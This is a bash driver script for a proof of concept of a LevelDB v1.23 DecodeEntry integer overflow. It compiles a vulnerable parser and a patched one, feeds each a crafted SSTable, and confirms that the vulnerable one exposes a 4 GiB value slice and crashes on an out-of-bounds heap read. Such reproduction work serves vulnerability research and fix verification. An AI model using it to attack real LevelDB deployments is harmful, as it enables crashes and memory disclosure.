#!/usr/bin/env bash
# LevelWrap -- LevelDB DecodeEntry integer overflow -> forged 4 GiB value slice
# and out-of-bounds heap read.
set -u
cd "$(dirname "$0")"
rm -rf build
mkdir -p build

python3 apply_fix.py vendor/leveldb/table/block.cc build/block_fixed.cc || exit 1

CXX_BIN="${CXX:-}"
if [ -z "$CXX_BIN" ]; then
  for c in clang++ c++ g++; do
    if command -v "$c" >/dev/null 2>&1; then CXX_BIN="$c"; break; fi
  done
fi
if [ -z "$CXX_BIN" ]; then
  echo "no C++ compiler found" >&2
  exit 1
fi
echo "== compiler: $CXX_BIN =="

CXXFLAGS="-std=c++17 -O0 -g -DLEVELDB_PLATFORM_POSIX=1 -DLEVELDB_COMPILE_LIBRARY=1 -Ivendor/leveldb -Ivendor/leveldb/include"
SOURCES="
vendor/leveldb/table/block_builder.cc
vendor/leveldb/table/filter_block.cc
vendor/leveldb/table/format.cc
vendor/leveldb/table/iterator.cc
vendor/leveldb/table/table.cc
vendor/leveldb/table/two_level_iterator.cc
vendor/leveldb/util/arena.cc
vendor/leveldb/util/bloom.cc
vendor/leveldb/util/cache.cc
vendor/leveldb/util/coding.cc
vendor/leveldb/util/comparator.cc
vendor/leveldb/util/crc32c.cc
vendor/leveldb/util/env.cc
vendor/leveldb/util/env_posix.cc
vendor/leveldb/util/filter_policy.cc
vendor/leveldb/util/hash.cc
vendor/leveldb/util/logging.cc
vendor/leveldb/util/options.cc
vendor/leveldb/util/status.cc
"

echo "== compiling vulnerable LevelDB v1.23 parser =="
timeout 60 "$CXX_BIN" $CXXFLAGS harness.cc vendor/leveldb/table/block.cc $SOURCES -lpthread -ldl -o build/harness_vuln || exit 1

echo "== compiling fixed parser (29465588 DecodeEntry check) =="
timeout 60 "$CXX_BIN" $CXXFLAGS harness.cc build/block_fixed.cc $SOURCES -lpthread -ldl -o build/harness_fixed || exit 1

set +e
./build/harness_vuln build/vuln.sst > build/vuln.out 2>&1
rc_v=$?
./build/harness_fixed build/fixed.sst > build/fixed.out 2>&1
rc_f=$?
set -e

echo
echo "== vulnerable LevelDB v1.23 =="
cat build/vuln.out
echo "exit=$rc_v"
echo
echo "== fixed DecodeEntry (upstream 29465588 hunk) =="
cat build/fixed.out
echo "exit=$rc_f"

if [ "$rc_v" -eq 0 ] &&
   grep -q '^ITERATOR_VALID key=a value_size=4294967295 status=OK$' build/vuln.out &&
   grep -q '^OOB_READ_SIGNAL=11$' build/vuln.out &&
   [ "$rc_f" -eq 0 ] &&
   grep -q '^ITERATOR_INVALID status=Corruption: bad entry in block$' build/fixed.out &&
   ! grep -q 'ITERATOR_VALID\|OOB_READ' build/fixed.out; then
  echo
  echo "EXPLOIT_MARKER: LEVELDB-ENTRY-LENGTH-OVERFLOW-CONFIRMED -- crafted SSTable triggers DecodeEntry uint32 wrap (1 + 0xffffffff = 0) in LevelDB v1.23, exposing a 4294967295-byte value slice that SIGSEGVs on read (OOB heap read); fixed 29465588 parser rejects the entry as Corruption"
  exit 0
fi
echo "FAILED: unexpected differential"
exit 1
